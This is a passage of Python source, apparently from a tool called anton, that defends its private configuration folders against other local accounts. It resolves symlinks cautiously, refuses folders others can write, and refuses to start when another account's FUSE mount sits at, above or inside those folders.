    link over, and any other error, such as EIO, is raised, so the check
    says to try again. Each link on the way is
    followed by its text (readlink), whoever owns it, up to `_MAX_LINKS`
    links in all: a link's text can't change, and only the writers of its
    folder, which passed, could replace it. An entry on one of ``fuse``,
    the devices of the FUSE mounts other accounts made
    (`_others_fuse_mounts`), refuses the link: that account's program
    reports whatever owner and mode it likes, so nothing there is what its
    lstat says. The device comes from that lstat, so a program that never
    answers it stalls the check.

    cowork's ``resolveRootsLink`` and cowork-server's ``_resolve_link`` take
    a link through the same folders, but they differ in three places. Both
    refuse the link for any error looking a name up in a sticky folder,
    where this one refuses only a missing name. cowork's refuses such a
    mount's top by its path in the mount table, before it looks at the
    entry, so a program that never answers stalls nothing there. And
    cowork-server reads its mount table only for the settings files it
    reads (``_judge_the_users_file``), by device as this does: their
    folder, their own name and the file a link ends on, not each entry on
    a link's way, so its ``_resolve_link`` takes such an entry, as for the
    skills copy, by the owner that mount reports.

    Returns the entry the resolution ends on, which may be a folder that
    ``..`` or the text's end leaves it at. Returns `_RootLink.REFUSED` for
    a folder on the way that another account can write, and
    `_RootLink.PASSED_OVER` for a resolution that reads nothing: past
    `_MAX_LINKS` links, through a file where a folder should be, or stopped
    behind folders that passed with ENOENT, ENOTDIR, EACCES or ELOOP. Any
    other error, such as EIO, is raised.

    It reads paths, not descriptors: every folder it passes is one only the
    user, root or an administrator can write, or a sticky folder where the
    entry it looked up is root's or the user's, so no other account can
    change what a later read of the same path finds.
    """
    user = os.getuid()
    links = 1
    sticky = False
    here = "/" if text.startswith("/") else start
    pending = deque(_link_steps(text))
    try:
        while pending:
            step = pending.popleft()
            if step == "..":
                here = os.path.dirname(here)
                continue
            here_st = os.lstat(here)
            passage = _folder_passage(here_st)
            if passage is _Passage.OPEN:
                return _RootLink.REFUSED
            entry = os.path.join(here, step)
            try:
                st = os.lstat(entry)
            except OSError as exc:
                if passage is _Passage.STICKY and exc.errno in (errno.ENOENT, errno.ENOTDIR):
                    # Another account that can write the folder could make what is missing.
                    return _RootLink.REFUSED
                raise
            if passage is _Passage.STICKY:
                if st.st_uid not in (0, user):
                    return _RootLink.REFUSED
                sticky = True
            if st.st_dev in fuse:
                return _RootLink.REFUSED
            if stat.S_ISLNK(st.st_mode):
                links += 1
                if links > _MAX_LINKS:
                    return _RootLink.PASSED_OVER
                held = os.readlink(entry)
                pending.extendleft(reversed(_link_steps(held)))
                if held.startswith("/"):
                    here = "/"
                continue
            if not pending:
                return _LinkEnd(path=entry, st=st, through_sticky=sticky)
            if not stat.S_ISDIR(st.st_mode):
                return _RootLink.PASSED_OVER
            here = entry
        # The text ends at a folder, after ``..`` or with no name at all.
        return _LinkEnd(path=here, st=os.lstat(here), through_sticky=sticky)
    except OSError as exc:
        if exc.errno in _LEADS_NOWHERE_ERRNOS:
            return _RootLink.PASSED_OVER
        raise


def _resolve_roots_link(
    *, link: Path, dir_fd: int | None, groups: frozenset[int], inside: str, fuse: frozenset[int]
) -> _Resolution:
    """Where ``link``, which root or an administrator made with one name in ``~/.anton``, leads (`_Resolution`).

    The link is read (readlink) by its name in the folder ``dir_fd`` when
    one is given, and by its path otherwise, and resolved from its own
    folder's real path (`_follow_link`). The entry the resolution ends on
    decides the rest (`_link_end_taken`). A folder it keeps there that sits
    outside ``inside``, the real path of the folder the check looks at, is
    taken with everything below it (`_judge_folder_outside`): neither the
    one-time walk nor `OwnEntryCheck` follows the link to look there, and a
    reader that lists the folder reads what it holds. FileNotFoundError
    reading the link itself, gone since its lstat, is raised as it is, and
    so is any other error the resolution raises, such as EIO. ``fuse``
    holds the devices of the FUSE mounts other accounts made
    (`_others_fuse_mounts`): an entry on one refuses the link, since that
    account's program reports whatever owner and mode it likes there.
    """
    text = os.readlink(link.name, dir_fd=dir_fd) if dir_fd is not None else os.readlink(link)
    end = _follow_link(start=os.path.realpath(link.parent), text=text, fuse=fuse)
    if isinstance(end, _RootLink):
        return _Resolution(taken=end)
    taken = _link_end_taken(end, groups=groups)
    if taken is _RootLink.KEPT and stat.S_ISDIR(end.st.st_mode) and _outside(end.path, inside=inside):
        below = _judge_folder_outside(end, groups=groups, inside=inside, fuse=fuse)
        return below._replace(through_sticky=below.through_sticky or end.through_sticky)
    return _Resolution(taken=taken, through_sticky=end.through_sticky)


def _outside(path: str, *, inside: str) -> bool:
    """Whether ``path``, a real path, sits outside the folder whose real path is ``inside``."""
    return path != inside and not path.startswith(inside.rstrip(os.sep) + os.sep)


def _link_end_taken(end: _LinkEnd, *, groups: frozenset[int], opened: bool = False) -> _RootLink:
    """How a link of root's or an administrator's is taken by the entry its resolution ends on (`_follow_link`).

    `_RootLink.KEPT` for the user's own entry, and for root's or an
    administrator's regular file or folder that no group or other account
    can write and that the user can read: by its mode bits for a user in
    ``groups`` (`_users_access`; read for a file, read and search for a
    folder), and by the kernel (``os.access`` on its path, which holds no
    link). `_RootLink.REFUSED` for another account's entry.
    `_RootLink.PASSED_OVER` for anything else of root's or an
    administrator's: one its group or others can write, one the user can't
    read, and anything but a regular file or folder. cowork's
    ``finalOfLink`` and cowork-server's ``_judge_link_end`` take it the same
    way.

    With ``opened``, ``end.st`` is the fstat of an open that read the file
    (`OwnEntryCheck.read_file`): the kernel let the user read it then, so
    no name is asked again.
    """
    st = end.st
    if st.st_uid == os.getuid():
        return _RootLink.KEPT
    if is_another_account(st.st_uid):
        return _RootLink.REFUSED
    if stat.S_ISDIR(st.st_mode):
        need, ask = stat.S_IROTH | stat.S_IXOTH, os.R_OK | os.X_OK
    elif stat.S_ISREG(st.st_mode):
        need, ask = stat.S_IROTH, os.R_OK
    else:
        return _RootLink.PASSED_OVER
    if st.st_mode & _SHARED_WRITE_BITS or _users_access(st, groups=groups) & need != need:
        return _RootLink.PASSED_OVER
    return _RootLink.KEPT if opened or os.access(end.path, ask) else _RootLink.PASSED_OVER


def _judge_folder_outside(top: _LinkEnd, *, groups: frozenset[int], inside: str, fuse: frozenset[int]) -> _Resolution:
    """How a link of root's or an administrator's is taken that leads to ``top``, a folder outside the checked one that `_link_end_taken` keeps, by everything below it.

    A reader that lists the folder reads each entry in it, as the skills
    store does through ``~/.anton/skills -> /opt/skills`` and the vault
    through a linked ``data_vault``, and neither the one-time walk nor
    `OwnEntryCheck` follows the link to check them. So each entry below is
    taken as a link's end is (`_link_end_taken`): the user's own counts, and
    so does root's or an administrator's regular file or folder that no
    group or other account can write and that the user can read; another
    account's entry refuses the link, and anything else of root's passes it
    over. Each link there is resolved (`_follow_link`) and taken by the
    entry it ends on. Every folder listed must also be one no other account
    can write (`anton.utils.account_directory.exposure`), since such an
    account could add an entry after the check: the user's own folder that
    its group or others can write refuses the link. Nothing there is
    changed: no mode, no copy, no record. A file with a second name counts
    like one with a single name, since every folder that holds it passed.

    The first entry found that doesn't count decides, each folder's entries
    taken in sorted order and the folders below taken last listed first, so
    the look into a large tree, such as a system folder, stops there:
    `_RootLink.REFUSED` or `_RootLink.PASSED_OVER`. So a folder that holds
    both root's entry the user can't read and another account's entry is
    refused or passed over by whichever comes first; either outcome reads
    nothing through the link, and a refusal would need the whole tree
    listed. `_RootLink.KEPT` when every entry counts, with whether a link
    below took an entry in a sticky folder (`_Resolution`). Each folder is listed
    once, by its device and inode, so a link that leads back into the tree
    ends there, and one that leads into the checked folder, which its own
    checks cover, is not listed. An entry gone since its folder was listed
    is skipped, and a folder or an entry the user can't read passes the link
    over. Any other error is raised. An entry on one of ``fuse``, the
    devices of the FUSE mounts other accounts made (`_others_fuse_mounts`),
    refuses the link, as `_follow_link` refuses one on its way.
    """
    pending = [top]
    listed: set[tuple[int, int]] = set()
    sticky = False
    while pending:
        folder = pending.pop()
        if (folder.st.st_dev, folder.st.st_ino) in listed:
            continue
        listed.add((folder.st.st_dev, folder.st.st_ino))
        if exposure(folder.st) is not Exposure.NONE:
            return _Resolution(taken=_RootLink.REFUSED)
        try:
            names = sorted(os.listdir(folder.path))
        except (FileNotFoundError, NotADirectoryError):
            continue
        except PermissionError:
            return _Resolution(taken=_RootLink.PASSED_OVER)
        for name in names:
            path = os.path.join(folder.path, name)
            try:
                st = os.lstat(path)
                if st.st_dev in fuse:
                    return _Resolution(taken=_RootLink.REFUSED)
                if stat.S_ISLNK(st.st_mode):
                    end = _follow_link(start=folder.path, text=os.readlink(path), fuse=fuse)
                else:
                    end = _LinkEnd(path, st)
            except FileNotFoundError:
                continue
            except PermissionError:
                return _Resolution(taken=_RootLink.PASSED_OVER)
            if isinstance(end, _RootLink):
                return _Resolution(taken=end)
            taken = _link_end_taken(end, groups=groups)
            if taken is not _RootLink.KEPT:
                return _Resolution(taken=taken)
            sticky = sticky or end.through_sticky
            if stat.S_ISDIR(end.st.st_mode) and _outside(end.path, inside=inside):
                pending.append(end)
    return _Resolution(taken=_RootLink.KEPT, through_sticky=sticky)


def _entry_unreadable(*, path: Path, shown: str) -> PrivateFolderRefused:
    return PrivateFolderRefused(
        errno.EACCES,
        f"anton could not read {shown}, so it may belong to another account, and anton won't use this folder. "
        "Remove it, or make it yours, then try again",
        str(path),
    )


def _walk_unfinished(*, path: Path, shown_from: Path, cause: OSError) -> PrivateFolderRefused:
    reason = cause.strerror or str(cause)
    return PrivateFolderRefused(
        cause.errno or errno.EIO,
        f"anton could not finish checking what {os.path.relpath(path, shown_from)} holds ({reason}), "
        "so it won't use it yet. Try again",
        str(path),
    )


def _owner_check_unfinished(*, path: Path, what: str, cause: OSError) -> CheckUnfinished:
    """Why `OwnEntryCheck` refuses a folder, for now, when reading ``what``'s owner failed for another reason.

    An error such as EIO says nothing about who owns the entry, so it can't
    pass; a later run can read it.
    """
    reason = cause.strerror or str(cause)
    unfinished = CheckUnfinished(
        cause.errno or errno.EIO,
        f"anton could not finish checking {what} ({reason}), so it won't use this folder yet. Try again",
        str(path),
    )
    unfinished.reason = reason
    return unfinished


#: The mode bits that let the group or others write an entry.
_SHARED_WRITE_BITS = stat.S_IWGRP | stat.S_IWOTH


def _remove_folders_others_could_write(
    *, root: _TreeFolder, names: tuple[str, ...], shown_from: Path, owners: _Owners
) -> bool:
    """Remove every folder of ``names`` in ``root`` when another account can write one of them, or an entry below it.

    `check_private_tree_once` calls it before its walk. Each name is read by
    lstat: a link, or a folder another device is mounted on, is left to the
    walk, never followed or entered. On macOS and Linux the folders are read
    and removed through ``root``'s descriptor, and only proven exposure
    removes them (`_proven_exposure_below`): another account owns an entry,
    its other-write bit is set, or its group-write bit is set and its group
    has a member other than the user and the administrators, or members that
    can't be read. So a folder that umask 002 made group-writable for a
    group only the user is in, as Ubuntu's user-private group is, stays. A
    link below them counts for nothing, since its mode means nothing. An
    entry that can't be read is not proven: when no other entry is exposed,
    the folders stay, after a warning. Where the filesystem keeps no modes,
    they say nothing about other accounts either, and nothing is removed;
    where it records no owner, only the mode bits count. On Windows a mode
    never says who could write, so the folders are removed when ``root``
    sits outside the user's profile, where the list a folder inherits there,
    such as from ``C:\\``, lets other accounts write; the profile's own list
    keeps them out of a folder inside it.

    One warning names the removal. A folder that can't be removed, such as
    one holding an entry another account owns, refuses ``root`` with a
    message that names it and says to remove it, and the walk then leaves no
    marker, so the next visit tries again. In ``~/.anton``, when a folder of
    root's in it stops the removal (`_RemovalBlocked`), as running anton
    with sudo can leave one that holds a file every account can write, the
    user can't remove it either. That folder is passed over and recorded
    (`left_unread`) instead, as the walk passes over root's entries it
    can't take, and ``~/.anton`` is kept: the scratchpad then keeps its
    venvs and saved sessions in a folder of its own
    (`anton.core.backends.local.default_venvs_base`), so nothing in it runs.
    The walk that follows still refuses another account's entry it finds
    there, and the start names root's folder for repair, after
    which the next start removes it. Returns True when it passed a folder
    over this way, so the walk leaves no marker and the next start tries
    the removal again.

    In ``~/.anton`` a folder of root's that the user can't read
    (`_RootEntry.PASSED_OVER`), as running anton with sudo can leave it, is
    passed over and recorded (`left_unread`), as the walk passes it over:
    only root can have written in it, and the user can neither scan nor
    remove it.
    """
    present: list[str] = []
    for name in names:
        try:
            st = root.lstat(name)
        except FileNotFoundError:
            continue
        except OSError as exc:
            raise _walk_unfinished(path=root.path, shown_from=shown_from, cause=exc) from exc
        if owners.root_entry(st, entry=name, dir_fd=root.fd) is _RootEntry.PASSED_OVER:
            path = root.path / name
            _keep_root_leftover(path=path, shown=os.path.relpath(path, shown_from), unread=True)
            continue
        if stat.S_ISDIR(st.st_mode) and not _is_name_surrogate(st) and st.st_dev == root.st.st_dev:
            present.append(name)
    if not present:
        return False
    if root.fd is None:
        if keeps_profile_list(path=root.path):
            return False
    else:
        proven = _Proven.NOT_EXPOSED
        try:
            if owners.modes_kept():
                for name in present:
                    found = _proven_exposure_below(
                        dir_fd=root.fd, name=name, device=root.st.st_dev, compare_owners=owners.recorded()
                    )
                    if found is _Proven.EXPOSED:
                        proven = found
                        break
                    if found is _Proven.NOT_PROVEN:
                        proven = found
        except OSError as exc:
            raise _walk_unfinished(path=root.path, shown_from=shown_from, cause=exc) from exc
        if proven is _Proven.NOT_PROVEN:
            _log.warning(
                "Kept the scratchpad's saved sessions and environments in a .anton folder: anton could not read an "
                "entry in them, so it could not tell whether another account could write them",
                extra={"event": "scratchpad_folders_not_proven"},
            )
        if proven is not _Proven.EXPOSED:
            return False
    removed = 0
    passed_over = False
    for name in present:
        path = root.path / name
        try:
            _remove_tree_at(parent=root, name=name)
        except OSError as exc:
            if owners.at_home and isinstance(exc, _RemovalBlocked) and exc.owner == 0 and exc.filename:
                # The user can neither empty nor remove root's folder: passed
                # over, as the walk passes over root's entries it can't take.
                blocked = Path(os.fsdecode(exc.filename))
                _keep_root_leftover(path=blocked, shown=os.path.relpath(blocked, shown_from), unread=True)
                passed_over = True
                continue
            reason = exc.strerror or str(exc)
            raise PrivateFolderRefused(
                exc.errno or errno.EIO,
                f"anton could not remove {os.path.relpath(path, shown_from)}, which other accounts could write "
                f"({reason}), so it won't use this folder. Remove it, then try again",
                str(path),
            ) from exc
        removed += 1
    if removed:
        _log.warning(
            "Removed the scratchpad's saved sessions and environments from a .anton folder, which other accounts "
            "could write; the scratchpad makes them again",
            extra={"event": "scratchpad_folders_removed", "count": removed},
        )
    return passed_over


def _mount_id(fd: int | None) -> str | None:
    """Linux mount IDs also distinguish bind mounts of the same filesystem.

    None off Linux, and where Linux gives no mount ID: with no /proc, whose
    fdinfo then can't be opened (FileNotFoundError), or on a kernel whose
    fdinfo has no ``mnt_id:`` line, such as Linux before 3.15 or an older
    gVisor sandbox. Such a system gives no ID for any descriptor, so each
    caller's st_dev check is then the only boundary, and a bind mount of the
    same filesystem below a walked or removed folder counts as part of it.
    Only the user or root can mount one there. Every other error, such as
    EMFILE or EACCES, raises: an ID missing for one descriptor beside
    another's would read as another mount, and the walk would pass that
    folder by unchecked. cowork-server's ``_mount_id`` reads the same way.
    """
    if fd is None or not sys.platform.startswith("linux"):
        return None
    try:
        info = open(f"/proc/self/fdinfo/{fd}", encoding="ascii")
    except FileNotFoundError:
        return None
    with info:
        for line in info:
            if line.startswith("mnt_id:"):
                return line.split()[1]
    return None


class _MountLine(NamedTuple):
    """One line of Linux's ``/proc/self/mountinfo`` (`_parse_mount_table`)."""

    #: The mount's ID, as `_mount_id` reads it from a descriptor's fdinfo.
    mount_id: str
    #: The device every entry on the mount reports (``st_dev``), from its ``major:minor``.
    device: int | None
    #: Its filesystem type, such as ``ext4`` or ``fuse.sshfs``.
    fs_type: str
    #: Its source, such as ``/dev/sda1``, ``/dev/loop0`` or ``server:/export``.
    source: str
    #: Its superblock options, such as ``user_id=1001`` for a FUSE mount.
    super_options: tuple[str, ...]
    #: Its top, the path it is mounted at, with mountinfo's octal escapes read.
    mount_point: str = ""


def _mount_table_text() -> str:
    """``/proc/self/mountinfo`` as the kernel wrote it, for `_parse_mount_table`; an error opening or reading it is raised.

    ``newline=""`` keeps each carriage return as it is. Text mode's default
    reads a carriage return as a newline, and the kernel writes one in a
    mount's path as it is, so the top of a mount another account named with
    one would end its line there, and the line would lose its filesystem
    type.
    """
    with open("/proc/self/mountinfo", encoding="utf-8", errors="surrogateescape", newline="") as table:
        return table.read()


def _parse_mount_table(text: str) -> list[_MountLine]:
    """The lines of ``text``, as ``/proc/self/mountinfo`` holds them, in order.

    Each line holds the mount ID, its parent's, the device, the root, the
    mount point, the mount options and optional fields, then ``-``, the
    filesystem type, the source and the superblock options. A path there
    holds no space, which mountinfo writes as an octal escape
    (`_unescaped_mount_path`). cowork's ``linuxMountTable`` reads it the same way.

    The kernel ends each line with a newline, and escapes a space, a tab, a
    newline and a backslash in a path but no other character, so the text
    is read with each carriage return kept (`_mount_table_text`) and split
    at newlines alone.
    `str.splitlines` also splits at a carriage return, a form feed and
    Unicode's line and paragraph separators, any of which another account
    can put in the name of a folder it mounts its filesystem on, and the
    line for that mount would then lose its filesystem type, so every check
    that reads the table would miss it.
    """
    lines: list[_MountLine] = []
    for line in text.split("\n"):
        fields = line.split(" ")
        if len(fields) < 5:
            continue
        try:
            separator = fields.index("-", 6)
        except ValueError:
            separator = -1
        after = fields[separator + 1 :] if separator >= 0 else []
        lines.append(
            _MountLine(
                mount_id=fields[0],
                device=_device_of(fields[2]),
                fs_type=after[0] if after else "",
                source=after[1] if len(after) > 1 else "",
                super_options=tuple(after[2].split(",")) if len(after) > 2 else (),
                mount_point=_unescaped_mount_path(fields[4]),
            )
        )
    return lines


def _unescaped_mount_path(field: str) -> str:
    """The path a mountinfo field names, whose space, tab, newline and backslash the kernel writes as ``\\040``, ``\\011``, ``\\012`` and ``\\134``."""
    return re.sub(r"\\([0-7]{3})", lambda escape: chr(int(escape.group(1), 8)), field)


def _device_of(field: str) -> int | None:
    """The device a mountinfo ``major:minor`` field names, as ``st_dev`` reports it, or None for a field that names none."""
    major, _, minor = field.partition(":")
    if not (major.isascii() and major.isdigit() and minor.isascii() and minor.isdigit()):
        return None
    return os.makedev(int(major), int(minor))


def _is_fuse_of_another_account(mount: _MountLine) -> bool:
    """Whether ``mount`` is a FUSE mount another account made.

    fusermount lets any account that can write a folder or a file mount its
    own filesystem there, and the kernel records that account as the mount's
    ``user_id``. With ``user_allow_other`` in ``/etc/fuse.conf`` the user's
    processes then read what that account's program serves, with whatever
    owner and mode it reports, such as the user's own uid, so no owner
    check holds there. Root's mount, an administrator's, who can act as root
    already (`is_administrator`), and the user's own are no other account's;
    a ``user_id`` that is no number is. The kernel takes no FUSE mount
    without a ``user_id`` and writes it for every one, so a FUSE line that
    names none is one the table's reading lost, and it counts as another
    account's, so a gap in the reading never passes such a mount. cowork's
    ``isFuseMountOfAnotherAccount`` and cowork-server's
    ``_is_fuse_of_another_account`` take the same rule.
    """
    if not (mount.fs_type in ("fuse", "fuseblk") or mount.fs_type.startswith("fuse.")):
        return False
    owner = next(
        (option.removeprefix("user_id=") for option in mount.super_options if option.startswith("user_id=")), None
    )
    if owner is None:
        return True
    if owner in (str(os.getuid()), "0"):
        return False
    return not (owner.isascii() and owner.isdigit()) or not is_administrator(int(owner))


def _others_fuse_mounts() -> frozenset[int]:
    """The devices of the FUSE mounts another account made (`_is_fuse_of_another_account`), on Linux.

    Every entry on a FUSE mount, and on a bind mount of one, reports the
    mount's own device, which the kernel gives, not that account's program,
    so each check compares an entry's ``st_dev`` with these, on a kernel
    whose fdinfo gives no mount ID too (`_mount_id`). These checks are the
    second line behind the start's gate (`refuse_others_fuse_mounts_at_start`),
    for a mount made after the gate ran and for a file outside the folders
    it gates. cowork-server's ``_others_fuse_devices`` also tells such a
    mount by its device. Empty off Linux
    and where there is no ``/proc``. Any other error reading the table, such
    as EMFILE, is raised: each check turns it into a refusal that says to
    try again, since an empty answer would pass such a mount's files
    unchecked.
    """
    if not sys.platform.startswith("linux"):
        return frozenset()
    try:
        text = _mount_table_text()
    except FileNotFoundError:
        return frozenset()
    return frozenset(
        mount.device
        for mount in _parse_mount_table(text)
        if mount.device is not None and _is_fuse_of_another_account(mount)
    )


class OnOthersFuseMount(PrivateFolderRefused):
    """PrivateFolderRefused for an entry on a FUSE mount another account made (`_others_fuse_refused`).

    Once that mount is gone, another file sits at the name, so a reader that
    leaves a refused file out only until it changes, as the settings'
    ``.env`` chain does, takes it again without a restart.
    """


def _others_fuse_refused(*, path: Path, shown: str) -> OnOthersFuseMount:
    """Why anton won't use ``path``, which sits on a FUSE mount another account made (`_is_fuse_of_another_account`).

    Only root and the account that made such a mount can unmount it, so the
    message says to unmount it with sudo, or to ask an administrator to.
    """
    return OnOthersFuseMount(
        errno.EACCES,
        f"{shown} sits on a filesystem another account mounted, whose program reports whatever owner and mode it "
        "likes, so anton won't use it. Unmount it with sudo, or ask an administrator to, then try again",
        str(path),
    )


class StartRefused(PrivateFolderRefused):
    """PrivateFolderRefused for a start the gate refuses (`StartGate.refuse`), before anything looks into ``~/.anton`` or a project's ``.anton``."""


#: The start gate's refusal when another account's FUSE mount, whose top is
#: ``top``, sits at, above or inside the folder ``folder``
#: (`StartGate.refuse`). Each is shown in one line (`_shown_in_one_line`),
#: and the command uses the exact quoted top only when printable. cowork's ``startGateMessage`` and
#: cowork-server's ``_START_REFUSED_ON_OTHERS_FUSE`` give the same words,
#: with Cowork in place of anton, and show and quote the paths the same way.
#: Each refusal below is the same in all three, under the same name.
_START_REFUSED_ON_OTHERS_FUSE = (
    "anton won't start, because another account's FUSE mount at {top} sits at, above or inside {folder}, which "
    "anton keeps private to you. Unmount it{umount_command}, or ask an administrator to, then start "
    "anton again"
)

#: The start gate's refusal when another account's FUSE mount, whose top is
#: ``top``, sits at an entry of a folder on the way to the folder ``folder``,
#: and that folder's listing leaves open whether the way's next name finds
#: that entry (`_tops_the_listing_leaves_open`): the folder doesn't list the
#: name or the top's own name byte for byte, lists a name that folds to the
#: top's own name (`_fold_to_one_name`), or can't be listed. Each is shown,
#: with the same restriction on printable paths as above.
_START_REFUSED_BESIDE_OTHERS_FUSE = (
    "anton won't start, because another account's FUSE mount at {top} sits in a folder on the way to {folder}, "
    "which anton keeps private to you, and anton could not tell from that folder's listing that the way doesn't "
    "lead onto it. Unmount it{umount_command}, or ask an administrator to, then start anton again"
)

#: What the refusal above adds where the folder's listing worked, showed
#: the top's own name byte for byte, and showed neither the way's next name
#: nor a name that folds to the top's own name (`_LeftOpen.name_unlisted`):
#: that name may not be there yet, as a ``.anton`` anton hasn't made, and
#: once it is made, the listing shows it and the walk goes on by it.
#: ``missing`` is its full path (`_GateReach.missing`), shown in one line
#: (`_shown_in_one_line`), and ``mkdir_missing`` is that shown path as one
#: word for a POSIX shell, as ``shlex.quote`` writes it. ``missing`` is never
#: shown from the home folder, since ``shlex.quote`` writes a ``~`` as a
#: name, and ``mkdir`` would then make a folder named ``~``.
_START_REFUSED_MAKE_IT_INSTEAD = (
    ". If {missing} isn't there yet, make it (mkdir -m 700 {mkdir_missing}) and start anton again instead"
)

#: The start gate's refusal when it can't read the mount table (`refuse_others_fuse_mounts_at_start`).
_START_REFUSED_TABLE_UNREAD = (
    "anton won't start, because it could not read the mount table (/proc/self/mountinfo) to check that no other "
    "account's FUSE mount sits at, above or inside the folders anton keeps private to you. Start anton again"
)

#: The start gate's refusal when it can't follow the path of the folder
#: ``folder``, shown in one line (`_shown_in_one_line`), far enough to tell
#: (`_resolve_beside_others_fuse`).
_START_REFUSED_FOLDER_UNRESOLVED = (
    "anton won't start, because it could not follow the path of {folder} to check that no other account's FUSE "
    "mount sits at, above or inside it. Start anton again"
)

#: The start gate's refusal when its look at ``holder``, a folder that holds
#: another account's FUSE mount whose top is ``top`` and that may be a folder
#: on the way to the folder ``folder`` by another spelling of its path, fails
#: with an error that ends no lookup of the user's, such as EIO
#: (`StartGate.same_entry`). Each is shown in one line (`_shown_in_one_line`).
_START_REFUSED_HOLDER_UNSEEN = (
    "anton won't start, because it could not look at {holder}, which holds another account's FUSE mount at {top}, "
    "to tell whether the way to {folder} passes through that folder. Start anton again"
)

#: The most links `_resolve_beside_others_fuse` follows on the way to one
#: folder, as Linux's own limit for one path. A path with more refuses the
#: start: the kernel's lookup gives ELOOP there, but `os.path.realpath`,
#: which the start runs on a ``~/.anton`` that is a link after the gate
#: (`_pin_private_dir`), follows one link at a time with no such limit, so it
#: would follow the 41st link onto whatever mount it leads to. cowork's
#: ``LINKS_FOLLOWED_MAX`` and cowork-server's ``_LINKS_FOLLOWED_MAX`` hold
#: the same number.
_LINKS_FOLLOWED_MAX = 40

#: The errors that end the start gate's walk of a path where it stands, as
#: they end the kernel's lookup there: nothing at the name (ENOENT,
#: ENOTDIR), a folder on the way the user may not search (EACCES, EPERM),
#: or a FUSE mount there whose program is gone (ENOTCONN). The table lists
#: such a mount as no other account's, since the gate judges another
#: account's mount by the table before it looks its name up, or lists it
#: nowhere, as one made after the table was read. The rest of the path is
#: then judged by its names (`_resolve_beside_others_fuse`), unless a ``..``
#: is among them. `os.path.realpath`, which the start runs after the gate on
#: a ``~/.anton`` that is a link (`_pin_private_dir`) and on the folder
#: ``--folder`` names (`anton.config.settings.AntonSettings.resolve_workspace`),
#: takes a name it can't look up for no link and walks on, so past a ``..``
#: it looks names up again, and follows links there that the kernel's
#: lookup never reaches. So such a path refuses the start. Any other error
#: is no such end, and refuses the start too: one the next lookup may not
#: meet, such as EIO, or ESTALE on a network share, and ELOOP, which
#: `os.path.realpath` passes, since it follows one link at a time
#: (`_LINKS_FOLLOWED_MAX`). The same errors at the gate's look at a folder
#: that holds such a mount show that no walk of the user's stands in that
#: folder (`StartGate.same_entry`). cowork's ``GATE_WALK_ENDS`` and
#: cowork-server's ``_GATE_WALK_ENDS`` hold the same errors.
_GATE_WALK_ENDS = frozenset({errno.ENOENT, errno.ENOTDIR, errno.EACCES, errno.EPERM, errno.ENOTCONN})


def refuse_others_fuse_mounts_at_start(folders: Iterable[tuple[Path, str]]) -> None:
    """The start's gate: refuse the start when another account's FUSE mount sits at, above or inside one of ``folders``, on Linux (`StartGate`).

    Each of ``folders`` is a folder's absolute path and the way a refusal
    shows it: ``~/.anton``, the working folder's ``.anton``, each ``.anton``
    the working folder is or sits in, and the ``.anton`` of the project
    ``--folder`` names (`anton.entry`). The CLI runs this before anything
    reads, writes, pins, walks or looks up a name in any of them, the
    settings' read of their ``.env`` files included.

    It reads Linux's mount table once and takes the FUSE mounts another
    account made, which is anyone but the user, root and the administrators
    (`_is_fuse_of_another_account`). With no such mount it looks up nothing
    at all; otherwise one `StartGate` judges every folder of the start, and
    looks at each folder off the walk's way at most once. A mount table that
    can't be read refuses the start (`_START_REFUSED_TABLE_UNREAD`). Off
    Linux this does nothing: the FUSE rule is Linux's, as it is for the
    per-file checks (`_others_fuse_mounts`), which stay as a second line for
    a mount made after the gate ran. They tell such a mount by the device an
    entry reports, so they compare no names.
    """
    if not sys.platform.startswith("linux"):
        return
    try:
        text = _mount_table_text()
    except OSError as exc:
        raise StartRefused(exc.errno or errno.EIO, _START_REFUSED_TABLE_UNREAD, "/proc/self/mountinfo") from exc
    tops = frozenset(mount.mount_point for mount in _parse_mount_table(text) if _is_fuse_of_another_account(mount))
    if tops:
        StartGate(tops=tops).refuse(folders)


class _PlacedTop(NamedTuple):
    """A top of a FUSE mount another account made that the start gate's walk compares its folders with (`_placed_tops`)."""

    #: The mount's top, as the table names it.
    top: str
    #: The names of the top's path, ``/`` first, as ``Path.parts`` gives them.
    names: tuple[str, ...]


def _placed_tops(tops: frozenset[str]) -> list[_PlacedTop]:
    """``tops``, in order, each with the names of its path, but for ``/`` and each top inside another of ``tops``.

    A top at ``/`` holds every path (`_resolve_beside_others_fuse`), and the
    outer top refuses the start before the walk reaches a top inside it, so
    the gate never looks at a folder on another account's mount. Sorted by
    their names, the tops inside a top follow it, so each is found by the
    last top kept.
    """
    placed: list[_PlacedTop] = []
    for names, top in sorted((Path(top).parts, top) for top in tops):
        if len(names) > 1 and not (placed and names[: len(placed[-1].names)] == placed[-1].names):
            placed.append(_PlacedTop(top=top, names=names))
    return sorted(placed)


class _HolderUnseen(Exception):
    """The start gate's look at a folder that holds another account's FUSE mount failed with an error that ends no lookup of the user's (`StartGate.same_entry`); the error is its cause."""

    def __init__(self, holder: str, top: str) -> None:
        """The folder at ``holder``, which holds the mount whose top is ``top``."""
        super().__init__(holder, top)
        self.holder = holder
        self.top = top


@dataclass
class StartGate:
    """The start's gate on Linux: the tops of the FUSE mounts another account made, by Linux's mount table, read once at the start (`refuse_others_fuse_mounts_at_start`).

    fusermount lets an account that can write a folder or a file mount its
    own filesystem there, and with ``user_allow_other`` the user's processes
    then read what that account's program serves, and write to it, whatever
    owner and mode it reports. "Another account" is anyone but the user,
    root and the administrators (`_is_fuse_of_another_account`). The gate
    runs before anton reads, writes, pins, walks or looks anything up in the
    folders it gates, and refuses the start when such a mount sits at, above
    or inside one of them (`refuse`), so no reader or writer there meets one
    that was mounted before the start. It asks nothing of a mount the table
    lists: it looks a name up only in a folder no such mount holds, and in a
    folder that holds one only by a name the folder lists byte for byte
    that isn't the mount's own name, even once both are folded
    (`_resolve_beside_others_fuse`). Off the walk's way it looks only at an
    entry of a folder on that way, where the walk's way and a top's way part
    there and the folder's listing can't tell the two names apart, at most
    once per start (`same_entry`), and only for a top that would change the
    verdict if that folder held it, where no such top is held with no look
    at all and no top sits at, above or inside the path the walk is walking
    by the table's own path (`first_held`). The checks each reader and
    writer makes stay, as a second line, for a mount made after the gate
    read the table.
    cowork-server's ``StartGate`` and cowork's ``FuseMountsSync`` keep the
    same state: the placed tops, ``seen`` and ``walked``, with a look that
    failed kept in ``seen`` for the rest of the start, as here.
    """

    #: The mount points of the FUSE mounts another account made, as the kernel resolves them.
    tops: frozenset[str]
    #: The tops the walk compares its folders with (`_placed_tops`).
    placed: list[_PlacedTop] = field(init=False, repr=False, compare=False)
    #: The device and inode of each folder above a top that the gate looked
